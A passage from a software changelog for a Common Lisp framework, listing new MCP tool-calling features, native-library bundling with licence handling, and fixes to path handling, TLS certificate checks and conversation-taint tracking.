  revisions with their `initialize` handshake. `make-connection` describes a server: its name,
  URL, `:token-source` (a function of the connection and a principal that returns a bearer
  token), `:per-user`, `:timeout` and `:call-timeout` (seconds, 30 and 120), and
  `:max-body-bytes` (8 MiB). `make-client` makes the client that talks to it, and nothing is
  sent until it is first used. `list-tools` reads a server's tools and gives them to no agent,
  leaving out a tool whose `inputSchema` is not an object schema or is larger than
  `*max-schema-characters*` (20000), and failing a listing that goes past `*max-list-pages*`
  (1000) pages, or that has a page whose `tools` member is missing or is not a list. A tool's
  description is clipped to `*max-description-characters*` (2000).
  `call-tool` calls one directly. `means-name` gives the name a tool is granted under.
  `grant-tools` registers the tools the app names in its required `:only` (a list, or `:all`)
  as means named `<connection>__<tool>`, and
  refuses with `tool-name-conflict`, registering nothing, when a name is taken. `revoke-tools`
  removes them. Each call uses the token of the turn's principal. A failed call is reported
  to the model and the turn goes on: `tool-error` for a result with `isError`,
  `request-failed` for a failed request, and `sign-in-needed` when the user must sign in, which
  also signals `authorization-required` and emits a `:sign-in-required` event. A tool call that
  may have run is never sent twice. Every request has a deadline of its own, one second past its
  timeout, whatever the transport does; a request given up at it keeps running on a
  `praxeon/mcp request` thread until it ends, and logs how it ended. At
  `*max-abandoned-requests*` (8) such threads on a client, the client refuses new requests until
  some finish. See `praxeon/docs/mcp.md`. OAuth sign-in is part 2.
- **praxeon: the `:tool-call` and `:tool-result` events carry `:source`, `:principal`, `:agent`
  and `:conversation`, and `:tool-result` carries `:outcome` and `:ms`** (#527).
  `register-means` takes a `:source` plist, such as `(:connection "docs" :tool "search"
  :per-user t)` for an MCP tool, and `:outcome` is
  `:ok`, `:error`, `:not-run` or `:unknown`, from `tool-error-result-outcome`. This is what a
  usage ledger needs to record a call, until #493 settles the usage interface.
- **aion/test-http: the HTTP server aion/http-client's tests ran, as its own system** (#527), so
  other test suites can run a server in the test image. Test support only.
- **praxeon: a means can report an error to the model, and the turn goes on** (#527). A means
  that signals `praxeon/conditions:tool-error-result` with a `:text` gives the model a tool
  result marked as an error, carrying that text, and `run-turn` runs its next step. Any other
  error from a means still ends the turn as `means-failure`, with `act`'s restarts, as before.
  The `:tool-result` event carries `:is-error t` for such a result. The Anthropic adapter
  already sent `is_error`; the OpenAI-compatible adapter, whose format has no such field, now
  starts the content with `Error: `.
- **praxeon: `run-turn` and `run-turn-through` take a `:principal`, the user the turn runs for**
  (#527). It is bound for the turn as `praxeon/actor:*principal*`, which a means reads when it
  is called, so each call acts with that user's credentials. It does not separate
  conversations: an agent has one history, from which every request is built, so each user needs an agent,
  or at least a history, of their own. A turn without a principal keeps the principal of an
  enclosing turn, so a delegated sub-turn runs for the same user.
- **`cons bin` copies libuv, mbedTLS and libgit2 beside the binary it dumps, for each one the
  app loads, and libgit2's source with it.** The build script a `cons init` project gets
  (`scripts/build-<name>.lisp`, for the agent, cli and web templates) now loads the Ouranos
  tree's `scripts/tree-natives.lisp` before the dump. For each of those libraries that the app's
  image loads, it copies the library into `bin/` and its licence into `bin/LICENSES/`, and it
  sets `aion/platform:*search-source-tree*` to NIL in the image, so the binary uses the copy
  beside it rather than the tree's `vendor/`. For libgit2 (`aion/libgit`) it also copies the
  source tarball that `libgit2.pin` names into `bin/SOURCES/`, and `COPYING` into
  `bin/LICENSES/libgit2-COPYING`. **An app that distributes the binary has to ship
  `bin/SOURCES/` and `bin/LICENSES/` with it**, because libgit2's licence, the GPL version 2 with
  a linking exception, requires its source to be available wherever the binary is distributed
  (ADR-0013, amendment of 2026-10-04). A `bin/<name>` from the web template runs on a machine
  without the tree and without libuv; copy `bin/` as a whole. The build stops with exit code 3,
  and says why, if one of these libraries was loaded from somewhere other than the tree's
  `vendor/` (a system copy, or a path in `AION_UV_LIBRARY`, `AION_TLS_LIBRARY` or
  `AION_LIBGIT_LIBRARY`), if this machine has no built copy of one the app loads, or if
  libgit2's tarball is missing or its sha256 does not match `libgit2.pin`. Other libraries the
  app loads from the system, such as OpenSSL for an app that uses it, are listed in the build's
  output and not copied. A project generated before this change keeps its old build script:
  replace it with the template's, or add the two forms after
  `(ensure-directories-exist "bin/")`. `scripts/build-desktop-app.lisp` uses the same file.
  (#513, #524)
- **hyperion/desktop: `run-app :placement-file` reopens the window where it was last time, on
  Windows.** Pass a path in the app's data directory. hyperion-view, given
  `--placement-file PATH`, writes the window's position, size and maximised state there when a
  drag ends, on a maximise or restore, and on close, as one line (`hyperion-view-placement 1
  LEFT TOP RIGHT BOTTOM MAXIMIZED`), and at the next start puts the window back there if that
  rectangle still lies inside a monitor's work area, allowing for the window's invisible resize
  borders so that a snapped window counts as inside; otherwise it opens centred. When the saved
  rectangle is on a monitor with different scaling from the one the window opens on, the
  borders are converted to that monitor's frame width, and the rectangle is set a second time
  after Windows rescales the window; neither has been measured on two monitors yet. A move made
  without dragging or resizing, such as Win+Shift+Arrow, is saved only at the next of those.
  The default, NIL, keeps no file. `hyperion-view --saved-placement PATH WL WT WR WB [BL BT BR
  BB [FROM TO]]` prints whether a saved placement would be used, with optional border widths
  and the frame widths to convert them between. `hyperion-view --exercise-placement PATH` opens
  a window from the file, moves, maximises, restores, minimises and closes it, and prints the
  file after each step and how many times the move wrote it; it is for CI. Rebuild
  `hyperion-view` to get it: an older build refuses `--placement-file` and exits 2.
  macOS and Linux accept the option and ignore it. With `HYPERION_VIEW_NO_WINDOW=1` in its
  environment, hyperion-view exits 3 instead of creating a window, on every OS; the view tests
  set it, so a test that reaches a window by mistake fails instead of opening one. (#485)
- **`cons bin` removes from `bin/` the libraries an earlier build copied there, before copying
  this build's** (#564). `carry-tree-natives` in `scripts/tree-natives.lisp` keeps a list of
  the files it copies into `bin/` in `bin/.carried-natives`, one path per line, relative to
  `bin/`. Each file is added to the list just before it is copied, so a build that stops
  part-way, or a copy that fails, still names everything it started to write. If such a copy
  fails without writing anything, a file that was already at that path in `bin/` is deleted by
  the next build; a copy that succeeded would have replaced it anyway. The next
  build deletes the files on that list, then copies again. So a library the app no
  longer loads, with its `bin/LICENSES/` file and, for libgit2, its `bin/SOURCES/` tarball, is
  no longer left in `bin/` and shipped. Files the list does not name, such as anything else an
  app keeps in `bin/`, are not touched. A `bin/` built before this change has no list, so its
  old copies stay until it is emptied once by hand. If a listed file cannot be deleted, for
  example because a copy of the binary is running, the build stops with exit code 3 and names
  the file. A line naming a path outside `bin/`, a link, a path through a linked directory, or a
  directory is reported and left. A `bin/.carried-natives` that is itself a link, dangling or
  not, is refused before it is read or written: `carry-tree-natives` signals
  `carried-list-refused`, which `scripts/tree-natives.lisp` exports, and exits with code 3,
  naming it. The check that a library will be carried and the copy now decide whether it is under
  the tree's `vendor/` with the same function, `vendored-library-p`. Before, through a tree
  reached by a symbolic link, the check could pass a library that the copy then left out as a
  system library. `scripts/build-desktop-app.lisp` uses the same function.
- **aion/libgit: local git repositories, over a libgit2 this tree builds from source** (#429).
  A new opt-in system. `init-repository` and `open-repository` return a repository, and
  `with-repository` closes it. `stage` adds changed files to the index and removes deleted ones.
  `commit` commits the index with HEAD as its parent and returns the new commit id. Both re-read
  the index first if another process, such as `git add` or `git checkout`, changed it. `history`
  lists commits newest first as `git log` does; with `:path`, the commits `git log -- PATH`
  lists, including a change of mode alone and with git's default simplification at merges.
  `read-at-revision` returns a file's octets as they were at a revision, and `diff-text`
  returns the patch between two revisions as `git diff` prints it, renames included. A failed libgit2 call signals `git-error`, which
  carries libgit2's code, class and message. The library is libgit2 1.9.7, pinned in
  `libgit2.pin` and built by `scripts/build-libgit2.lisp` with a C compiler alone; it is
  GPLv2 with the linking exception. `aion/libgit` loads it from `AION_LIBGIT_LIBRARY`, beside
  the image, or `vendor/libgit2/lib/`, and refuses with `libgit2-mismatch` a library that is
  not 1.9, was built without threads or with experimental SHA-256, or whose functions resolve
  to another libgit2 already loaded in the process. Fetching and pushing are not in this step. The gate
  runs its suite when `OURANOS_WITH_LIBGIT=1`, which CI sets.
- **hyperion/i18n: `translation-exists-p`, whether a key has a translation** (#490).
  `(translation-exists-p source locale key &key count)` is true when `translate` (or, with
  `:count`, `translate-plural`) would return text from the source rather than its
  `"[section/key]"` marker, looking in the locale and then the source's default locale. A
  component that wants its own fallback asks this instead of comparing `translate`'s result
  with the marker, which reads a translation whose text looks like a marker as missing. It is
  a generic function on the translation-source protocol: an app's own source, such as a
  DB-backed one, should implement it beside its `translate` method.
- **hyperion/i18n: a current translation source for the request** (#491).
  `*translation-source*` is bound per request by the middleware `wrap-translation-source`,
  given a source or a function of the request's environment that returns one, and locally by
  `with-translation-source`. It is registered with `aion/dynamic`, so a thread the request
  spawns through `aion/dynamic:inheriting` sees it. `translate-current` and
  `translate-plural-current` call `translate` and `translate-plural` with it, and signal
  `no-translation-source` when none is bound. A streaming response body sees the same source
  as its handler. A component that defined its own source variable can use this one instead.
- **hyperion/calendar: a month grid and a strip of days, as Spinneret components** (#489).
  A new opt-in system. `month-grid` renders a Monday-first month with previous and next links,
  and `days-strip` renders N consecutive days from any date. The caller supplies what a day
  shows (`:render-day`) and where days and months link (`:href-for-day`, `:href-for-month`).
  Dates are `"YYYY-MM-DD"` and months `"YYYY-MM"` strings, with `add-days`, `weekday`,
  `month-step`, `month-dates`, `today` (optionally in a zone, through `aion/tz`) and the
  validators beside them. Month and weekday names are translated under the `calendar` section
  by the request's `hyperion/i18n:*translation-source*`, falling back to English. Its
  stylesheet is served by `hyperion/assets` as `:calendar`: link `(hyperion/assets:url
  :calendar)`. `hyperion/assets` gains `first-party-p` to tell the tree's own files from the
  vendored ones. See `hyperion/docs/calendar.md`.
- **aion/pool: submitting a job takes no pool mutex, so several server-uv loops no longer wait
  on each other** (#466). `try-submit` reserves a place with an atomic count and puts the job on
  `sb-concurrency`'s lock-free queue, and each worker sleeps on its own semaphore, which a
  submitter signals only when it claims that worker from the stack of idle ones. The pool's
  behaviour is unchanged: the queue limit and the 503 when it is full, the worker count,
  draining on `stop-pool`, and reporting a job that signals. On macOS in `hyperion/bench` with
  4 loops and 8 workers, `/tile` went from about 96,800 to about 110,700 requests/s, against
  about 111,100 with handlers run on the loops. See "An app may have to act" for `pool-queued`.
- **Desktop bundles carry libgit2 when the app loads `aion/libgit`, with its source and its
  licence** (#429). `scripts/build-desktop-app.lisp` wakes and carries libgit2 as it does libuv and
  mbedTLS. libgit2 is GPLv2 with a linking exception, so the bundle also carries the pinned
  source tarball under `SOURCES/` and `COPYING` under `LICENSES/`, as ADR-0013's amendment of
  2026-10-01 records. The bundler refuses to build a bundle whose tarball's sha256 is not the
  one `libgit2.pin` records. `scripts/check-bundle-sources.lisp BUNDLE` checks a built bundle, and
  the three verify-bundle scripts run it. In a bundle, `aion/libgit` no longer looks in the source
  tree's `vendor/libgit2`, as `aion/uv` and `aion/tls` already did not (#472). The bundler now
  also finds licence files named `COPYING*`, and those beside the library in `lib/`.

- **praxeon/mcp: a long-running tool call can finish after the turn that started it, through the
  MCP Tasks extension** (#532). `make-connection :tasks t` declares the extension, so a server
  on the current revision may answer `tools/call` with a task. The task is saved in the
  client's task store (`make-client :task-store`; `make-memory-task-store` is the default and
  keeps tasks in the process), the model is told the work has started, and a `:task-started`
  event is emitted. The app's job runner calls `poll-tasks` on a schedule. It polls each due
  task once, with a token fetched for the task's principal at that moment, and returns a
  `finished-task` for each one that ended, with outcome `:ok`, `:error`, `:cancelled`,
  `:expired` or `:unknown`; `task-report` gives text for a later turn. `cancel-task` sends
  `tasks/cancel`; it and `poll-task` refuse a task of another connection before sending
  anything. An app with its own store implements `save-task`, `update-task`, `finish-task`,
  `announce-task`, `due-tasks` and `remove-task`; `update-task` and `finish-task` change only a
  record that is still there and not finished, so a poller that read a task before another
  finished it cannot write it back, and `announce-task` marks a finished record once, so
  `:task-finished` is sent once. A finished task stays in the store until `poll-tasks` returns
  it, so when an observer fails on any event, no finished task is lost: the next `poll-tasks`
  returns each one, and sends `:task-finished` for any it was not yet sent for. A task is kept
  as JSON with `task-to-json` and `task-from-json`. A task without the fields the specification
  requires fails the call with outcome `:unknown`. The time-to-live counts from when the client
  received the task, and a task is polled once more at its deadline before it expires. A task
  whose `ttlMs` is null expires after the connection's `:task-lifetime`, one day by default.
  After a failed poll the wait doubles with each failure in a row, from the poll interval up to
  the connection's `:task-backoff-cap`, five minutes by default, and `:sign-in-required` is
  emitted once for each run of sign-in failures, not on every poll. A failed poll is recorded
  even when an observer of `:sign-in-required` signals or an app's handler of
  `authorization-required` exits. `make-connection` refuses a `:task-lifetime` or
  `:task-backoff-cap` that is not a positive integer, and `make-client` refuses a task store
  that lacks a method for one of the six functions. The client declares no sampling or roots,
  and declares elicitation only when the app passes `:elicitation` to `make-connection` (#563),
  so a server must not ask a task for any other input; a task that does is cancelled, with a
  `:task-input-refused` event naming the request methods. See `praxeon/docs/mcp.md`,
  "Long-running calls".

### Fixed

- **aion/uv: on Windows, `make-directory` makes a path relative to a drive, such as `C:work`, in
  that drive's current folder** (#1111). Since #1095 it put a backslash after the drive and made
  `C:\work`, in the drive's root folder, with or without `:parents`. Before #1095 such a path
  reached libuv unchanged. Nothing in this repository passes one; for an app that does, the
  folder is made in the drive's current folder again, as before #1095.

- **aion/fs: `make-temporary-directory` takes an `:in` folder given as a string as a native name**
  (#1103). It passed `:in` through `uiop:ensure-directory-pathname`, which parses a string as a
  Lisp namestring, so a folder named, for example, `a[1]` named another path or none, and on Linux
  and macOS a backslash in the name was dropped. The new directory's own name is now added as a
  directory component rather than parsed.
- **A macOS desktop bundle relinks a carried library against a dependency that another carry
  step copied under a different file name** (#1130). `ouranos-carry:relink-bundle`, which runs
  after the three carry steps in `build-desktop-app.lisp`, matched a load command to a carried
  file by file name only. A library that records its dependency as `/build/libb.dylib`, while a
  step carried that dependency as `libb.1.dylib`, kept naming the build machine's path, and on a
  Mac without it dyld stopped with `Library not loaded`. `ouranos-carry:stamp-install-name` now
  takes `:source` and records each copy's install name before the stamp and the file it came
  from, in `ouranos-carry:*carried-origins*`, and `relink-bundle` also matches a load command by
  those.
- **aion/folder-watch: `watch-folder` given a pathname watches the folder it names when the last
  folder's name has brackets** (#1112). A pathname with no trailing separator, such as one
  `uiop:parse-native-namestring` gives for `/tmp/Photos [2026]`, went through
  `uiop:ensure-directory-pathname`, which escapes `[ ] * ?` in the last name, and on Linux and
  macOS a backslash too. On Windows the folder watched was `Photos ^[2026]`, so `watch-folder`
  signalled `aion/uv:file-not-found`, or watched that folder if it existed. A pathname is now
  given its native name with `aion/uv:native-path`, as a string already was.
- **`scripts/verify-bundle-macos.sh` now fails a carried dylib that has no install name, as
  check 1b was meant to** (#1131). It read `otool -D`'s second line with
  `head -n 2 | tail -n 1`, which returns otool's header line, the file's own path, when there is
  no second line, and that path is inside the bundle, so the check reported ok. Check 1b is now
  the script `scripts/check-install-names.sh <dir>`, which `verify-bundle-macos.sh` runs: it
  prints a line per dylib and exits 1 on a dylib it cannot read or that has no install name. It
  also accepts the directory with a trailing slash, which before made an install name inside the
  bundle read as a path outside it.
- **A macOS desktop bundle relinks a load command that names a carried library through `@rpath`,
  and no longer relinks one that names a different library with the same file name** (#1143).
  `ouranos-carry:relink-bundle` skipped every load command starting with `@`, so a library
  that records its dependency as `@rpath/libb.dylib` kept that name, and the bundle has no rpath
  that finds the carried copy. Each load command is now resolved on the build machine the way
  dyld would resolve it, from the file the dependent was copied from and the dependent's own
  rpaths. When it resolves to the source of a carried copy, it is rewritten to
  `@loader_path/<file name>`. When it resolves to some other file, it is left as it is, even if
  a carried library has the same file name or the same `@rpath/` install name, and the build
  prints a line naming it. A library linked against `/b/libb.dylib` is therefore no longer
  pointed at a carried `libb.dylib` copied from somewhere else. A load command that resolves to
  no file is matched by the install name recorded in `ouranos-carry:*carried-origins*`, and
  failing that by file name. `stamp-install-name` needs `:source` for a library to be matched
  by the file it resolves to.

- **hyperion/kit: two appearance pickers on one page no longer undo each other's choice, and a
  slow response no longer moves focus** (#1138). While a picker's request is in flight,
  `appearance-picker` now disables every picker's buttons on the page, not only its own: its
  form's `hx-disabled-elt` is `.hy-appearance-fields`, the class of each picker's fieldset, where
  it was `find fieldset`. Before, a press on a second picker during the request sent a second
  request carrying the old appearance cookie, and whichever response came last overwrote the
  other choice. `apply-appearance-js` gives focus back to the pressed button when the request
  ends only when focus is still on the body or nowhere, so a visitor who moved to another
  control while waiting keeps it.
- **aion/uv: a path string reaches libuv as written, so a file with a backslash in its name works
  on Linux and macOS** (#1093). Every function that takes a path ran it through `cl:namestring`,
  and on Linux and macOS that drops a backslash, so `a\b.txt` was used as `ab.txt`. The affected
  functions are:
  - `file-info`, `read-file`, `write-file`, `make-directory`, `delete-file*`, `delete-directory`,
    `rename-path`, `real-path` and `list-directory`;
  - `read-file-async`, `file-info-async` and `write-file-async`, and `watch`;
  - `aion/uv/net`'s `listen-pipe` and `connect-pipe`, and `aion/uv/process`'s `spawn` `:cwd`.

  A string is now passed through unchanged. A pathname is converted with
  `uiop:native-namestring`, after a logical pathname is translated, so on Windows it reaches
  libuv with backslashes, as does `uv-error-path` in a condition about it. Before, both had
  forward slashes. A string with backslashes on Windows also keeps them now. A wild pathname is
  refused with an error before libuv is called, and anything that is neither a string nor a
  pathname, `nil` included, signals `type-error`; before, `(make-directory nil)` made a folder
  named `NIL`. The new exported function `native-path` returns the string a path is given to
  libuv as.
  - `make-directory` with `:parents` creates nothing at or above the root. On Windows a root can
    be a drive, a server's share, or an extended-length prefix (`\\?\C:\`); before, the
    first two characters of a share or extended-length path were taken as a folder, and the
    call failed.
  - On Windows `watch` drops a trailing backslash from the folder's path, because libuv then
    reports each filename with a backslash in front of it. A root keeps its separator.
  - When `watch` cannot start, for example on a folder that does not exist, the handle is now
    closed rather than freed while the loop still held it. Before, `close-loop` afterwards could
    abort the process.

- **aion/fs, aion/libgit and aion/windows: a path given as a string is used as written** (#1096).
  These functions parsed a path string as a Lisp namestring, which reads `[`, `]`, `*` and `?` as
  wildcard syntax and, on Linux and macOS, drops a backslash, so a name containing any of them
  named another path or none. #1095 makes the same fix in aion/uv.
  - `aion/fs:delete-tree` failed with "No such file or directory" on Linux and macOS when the tree
    held a folder named, for example, `a[1]` or `b\c`. A ROOT given as a string is now
    taken as a native name too; before, a string naming a folder such as `a[1]` was parsed and the
    call failed.
  - On Linux and macOS, `aion/fs:delete-tree` no longer trims a backslash from the end of a name.
    A tree holding an entry whose name ends in a backslash failed at rmdir, and one holding an
    entry named just `\` recursed until SBCL exhausted its control stack, which ends the image.
  - `aion/fs:delete-tree` refuses a ROOT with `.` or `..` in it, as it already refused a
    filesystem root. `/..` names the filesystem root, and after a symbolic link `..` names the
    parent of the link's target.
  - `aion/fs:make-directory-link` returned a pathname for a different path when the link's name
    contained brackets.
  - `aion/libgit:init-repository` and `open-repository` take a directory string as a native name.
    `aion/libgit:stage` finds a file named with brackets, which signalled a wild-pathname error,
    and on Linux and macOS a file in a working directory whose name has a backslash, which it
    took for deleted and removed from the index.
  - `aion/windows:spawn-in-job` takes `:directory`, and an `:error` file, given as a string as a
    native name, and `aion/windows:find-executable` takes NAME and the directories on PATH as
    native names. Before, a folder, file or program named with brackets made the call fail.
- **aion/http-client: on Windows, a pinned request's read that returned is no longer reported as
  a timeout** (#1063). A request with `:connect-address`, which `fetch-public` makes, keeps its
  read timeout on Windows with a timer that closes the socket. When the timer fired just as a
  read returned, the read's data was dropped and `sb-sys:io-timeout` signalled. Now a read that
  returns is returned, and the timeout is signalled only for a read the timer ended. The
  `make-request` docstring now says that a request with `:connect-address` follows no redirect
  whatever `:follow-redirects` says, and that its own HTTP/1.1 is used on every OS, not only on
  Windows.
- **aion/http-client: a failure on a pinned connection no longer reconnects through DNS or sends
  the request again** (#985). A request with `:connect-address`, which `fetch-public` always
  makes, handed its connection to dexador on Linux and macOS. After any failure on it, such as a
  read timeout or a reset, dexador opened a second connection by resolving the URL's host name,
  bypassing the address `fetch-public` had checked, and sent the request again, a POST included.
  The pinned path now writes the request and reads the response itself on every platform, as it
  already did on Windows (#536), so it uses exactly one connection. Visible differences on Linux
  and macOS: the request asks for `Accept-Encoding: identity` instead of gzip; a pinned
  `send-request` does not follow redirects itself (`fetch-public` follows them, as before);
  responses are read under http1.lisp's limits and refused with `malformed-response` outside
  HTTP/1.1's grammar; an alist `:content` whose values are pathnames (dexador's multipart) is not
  supported there. As through dexador, the default `User-Agent` and `Accept: */*` are sent,
  string or octet content without a Content-Type is `text/plain`, and a request without content
  other than GET or HEAD sends `Content-Length: 0`. Those four are now also what the Windows
  pinned path sends.

- **aion/http-client: on Windows, a pinned request's `:read-timeout` and `fetch-public`'s
  `:deadline` end a read from a server that never answers** (#985). Neither did before: the
  socket's receive timeout had no effect on Windows, and the deadline shut the socket down,
  which did not wake the read there. Measured, a `fetch-public` with `:deadline 2` to such a
  server was still waiting after 20 seconds, so a user-supplied URL could hold a Windows caller
  for as long as the server kept the connection open. The read timeout now ends the read with
  an `http-error` whose phase is `:response` and whose detail says "I/O timeout", and the
  deadline closes the socket on Windows, so the fetch ends with `fetch-deadline-exceeded`.
- **praxeon/actor: `move-conversation` no longer lowers the new agent's conversation taint.** It
  copied the old agent's `agent-conversation-taint` over the new agent's, so a new agent made with
  `:conversation-taint :untrusted` and given a conversation recorded as `:clean` ended up `:clean`.
  The new agent now gets the higher of the two, in the order not recorded (`nil`), `:clean`,
  `:delegated`, `:untrusted`. A new agent made without the argument still takes the old agent's
  value. When a session's grant changes, `praxeon/web` moves the conversation onto the agent the
  app's rebuild function makes; that agent keeps the old value unless the rebuild function passes
  a higher one.

- **praxeon/ceiling: `verify-grant` refuses a signed payload that is not a grant** (part of #67).
  A payload that is not a JSON object, a `principal`, `group` or `audience` that is not a string,
  or `capabilities` that is not an array of strings now signals `grant-invalid`, which
  `praxeon/web` answers 401. Before, each signalled another error, answered 500.
- **praxeon/web: `GET /api/reload-epoch` and `GET /api/dev-error` exist only with `:dev t`**
  (part of #67). Before, every app answered them, without a session even when the app takes
  grants. The hot-reload poller that reads them is on the page only in a dev app.

- **cons: in a project made with `cons init --template web --db`, a pool that cannot be closed
  during cleanup no longer hides the error that caused the cleanup, and `*pool*` is always
  cleared** (#1006). When `open-database` could not make a store, or `start` could not start the
  server, and `conn:close-pool` then signalled as well, the caller saw the pool's error instead
  of the original one, and `*pool*` stayed set, so the next `open-database` refused with "the
  database is already open". Both cleanups now call the new `close-database-during-cleanup`,
  which logs a close failure with its condition type only and lets the original error continue.
  `close-database` clears `*pool*`, `*sessions*` and `*users*` even when closing the pool
  signals. A project made before this change can copy `close-database` and
  `close-database-during-cleanup` from the template's `src/db.lisp`.
- **A desktop bundle, and `cons bin`, refuse to carry a `vendor/libuv` whose `BUILT-FROM` stamp
  is missing or does not name `libuv.pin`** (#1001). Before this, a checkout that pulled a
  `libuv.pin` bump and did not run `scripts/build-libuv.lisp` shipped the old libuv with no
  message. `verify-natives-will-be-carried` in `scripts/tree-natives.lisp` now exits with code 3
  and names the stamp's version, the pin's version and the command
  `sbcl --script scripts/build-libuv.lisp`. A libuv built before #991 has no stamp and is refused
  until it is rebuilt once. `build-libuv.lisp` also deletes the old stamp before it compiles, so
  a `--force` rebuild that fails no longer leaves a stamp saying the library is current.

- **cons: in a project made with `cons init --template web --db`, `open-database` closes the
  pool only when making the session or user store did not finish** (#944). It used to close the
  pool from a `handler-bind` on `error`, which runs as soon as an error is signalled, so a store
  constructor that signalled an error and recovered from it through a restart carried on with a
  closed pool and failed with `mnemosyne/conn:pool-closed`. It now closes the pool from an
  `unwind-protect`, as the template's `start` already did. When a store cannot be made,
  `*pool*`, `*sessions*` and `*users*` are all `nil` afterwards. A project already generated
  keeps the old `open-database` in its own `src/db.lisp`; the change can be copied there by hand.

- **macOS bundles: a carried dylib no longer keeps the build machine's path as its install
  name** (#957). The tree's libuv was carried with the install name it was built with, an
  absolute path under the build machine's `vendor/`, and a library the runtime links, such as
  Homebrew's libzstd, kept its Homebrew path. Nothing loaded them by those names, but the
  shipped files named paths on the build machine. `build-desktop-app.lisp` and `cons bin` now
  set each carried dylib whose install name is an absolute path to
  `@executable_path/<file name>` and re-sign it ad hoc, through the new
  `ouranos-carry:stamp-install-name` in `scripts/carry-natives.lisp`. An install name that is
  already relative, such as `./libpdfium.dylib`, is left as it is. When `otool` exits
  non-zero on a Mach-O, as `/usr/bin/otool` does on a Mac without the Xcode Command Line Tools,
  the build stops with `carry-refused` instead of carrying the file unchanged; the relink of
  carried libraries that need each other stops the same way. When `install_name_tool` cannot
  set the new name, because the header has no room for it, the library is carried as it was
  and the build prints a warning. `build-desktop-app.lisp` now relinks the bundle's dylibs
  against each other after all three carry steps, through the new
  `ouranos-carry:relink-bundle`, because each step relinks only its own files: an app's
  `--carry` library that links Homebrew's libzstd, such as libarchive or libcurl, would
  otherwise have kept naming the Homebrew path once the runtime's libzstd was stamped, and
  stopped with `Library not loaded` on a Mac without Homebrew.
  `scripts/verify-bundle-macos.sh` warns, in its new check 1b, about any carried dylib whose
  install name is an absolute path outside the bundle, and fails when it cannot read one.

- **aion/http-client: a pinned https request refuses a certificate whose common name matches
  the host when its subject alternative names do not** (#917). On Linux and macOS, cl+ssl checks
  a certificate's common name whenever none of its alternative names match, which RFC 6125
  section 6.4.4 does not allow. A request with `:connect-address`, which `fetch-public` always
  uses, now checks the host against the certificate's DNS and IP alternative names only, and uses
  the common name only for a certificate that has none. A request without `:connect-address`
  goes through dexador and cl+ssl's own check, and still accepts the common name; fixing that
  would mean patching cl+ssl for the whole image. Windows is not affected, because it does not
  use cl+ssl.

- **aion/tls: a server key that is an RSA key in PKCS#8 form is refused with
  `aion/tls:unsupported-private-key`, which says how to convert it** (#914). mbedTLS 4.1.1
  cannot check an RSA key in PKCS#8 form (a PEM file beginning `-----BEGIN PRIVATE KEY-----`,
  which `openssl req -newkey rsa` writes) against its certificate. Before, `make-server-config`
  signalled "the private key is not the key of the certificate it was given with", even for the
  right key, and `certificate-chain-matches-key-p` returned false. Now both signal
  `unsupported-private-key`, a `tls-error`, whose message gives the conversion:
  `openssl rsa -in KEY -traditional -out KEY-PKCS1`. A server key must be an EC key, in either
  form, or an RSA key in PKCS#1 form (`-----BEGIN RSA PRIVATE KEY-----`). A key that does not
  match its certificate is reported as before. The restriction is lifted when a TF-PSA-Crypto
  release carrying upstream commit 841da2ad is pinned.

- **aion/uv: `ensure-available` keeps signalling `libuv-abi-mismatch` after a failed ABI check,
  instead of treating libuv as available from the second call on** (#940). `load-libuv` marks
  libuv loaded before `verify-abi` runs, and `ensure-available` checked the ABI only while libuv
  was not loaded, so a libuv that loaded but failed the check was used on every later call in
  the same image. The check now runs until it has passed. New:
  `aion/uv/ffi:abi-verified-p`, true once `verify-abi` has passed against the libuv now loaded.

- **aion/http-client: on Windows, a pinned https request to an IPv6 address written in a long
  form verifies the certificate against the address's canonical form** (#921). The Windows path
  removed the brackets from the URL's host and passed the rest on as it was, so
  `https://[0:0:0:0:0:0:0:1]/` was verified against `0:0:0:0:0:0:0:1`. It now uses the same
  name as Linux and macOS (since #915): the address as usocket writes it, here `::1`.

- **aion/http-client: an https request to an IPv6 address such as `https://[::1]/` verifies the
  certificate against the address, and a request to any IP address sends no SNI name** (#915).
  On Linux and macOS, a request through a pinned connection (`:connect-address`, which
  `fetch-public` uses) passed the URL's host to cl+ssl unchanged. For an IPv6 address that host is
  `[::1]` with brackets, so cl+ssl sent `[::1]` as the SNI name and checked the certificate
  against `[::1]`, which no certificate names, and the request was refused. Now an IP address is
  checked without brackets against the certificate's IP address names (`::1` and
  `0:0:0:0:0:0:0:1` are the same address), and no SNI name is sent for an IPv4 or IPv6 address,
  as RFC 6066 requires. Requests to host names are unchanged. Windows is not affected, because
  it does not use cl+ssl.

- **aion/tls: a client reads data a TLS 1.3 server sent after its session tickets** (#536).
  OpenSSL and most CDNs send session tickets right after a TLS 1.3 handshake. mbedTLS 4.1.1
  handles each over several calls of `mbedtls_ssl_read`, and returns `WANT_READ` while records
  sent after it are still in the input. `aion/tls` took that as "wait for the network". A
  response sent before the server closed was then reported as `aion/tls:tls-truncated`, which
  happened on example.com. `engine-read` now reads again while fed input remains, and stops
  after `+max-idle-reads+` calls that read nothing. `aion/tls:make-server-config` takes a new
  `:session-tickets` count, so an `aion/tls` server can send TLS 1.3 tickets the way OpenSSL does.
  The regression test uses it against a local server.

- **cons/coalton-repl and hades/open: the threads they create can be interrupted when they were
  started while an interrupt was deferred** (#896, the remaining sites of #541). On Linux and
  macOS, `cons/coalton-repl:eval-input` called from inside `sb-sys:without-interrupts`, for
  example from a server request thread during such a step, made an evaluation thread that could
  not be interrupted, so `:time-limit` and `cancel-evaluation` could not stop it and the
  evaluation was left running. `hades/open`'s reaper threads, made by `reveal-path` and
  `open-url`, had the same defect. Each now calls `aion/dynamic:unblock-interrupts` first.
  `aion/windows:shell-open`'s thread and the `aion/windows/com` apartment thread call it too.
  On Windows this changes nothing, because SBCL for Windows does not give a new thread its
  creator's mask. `cons/coalton-repl`, `hades/open`, `aion/windows` and `aion/windows/com` now
  depend on `aion/dynamic`, which has no dependencies of its own.

- **hyperion/dev: a file saved in the same second as the reloader's last poll is reloaded** (#658).
  The reloader compared write dates only, and a write date has a resolution of one second, so
  such a save kept its date and was not reloaded until the file was saved again. For a file
  written in the last two seconds, each poll now also compares its size and a hash of its
  contents. The window is `hyperion/dev:*recent-seconds*`; raise it for files on a network share
  whose clock runs ahead of this machine's. A poll does not open other files:
  - an older file is only dated;
  - a recent file is stat'ed first, and only a regular file is read, so a FIFO under a watched
    root cannot block the reloader;
  - a regular file over 1 MiB is not hashed, and with the same date and size counts as
    unchanged.

- **hyperion/desktop: the `:browser` shell opens its URL with no shell on Windows, and opens
  only http and https URLs** (#851). `run-app` with `:shell :browser` ran `cmd /c start "" URL`
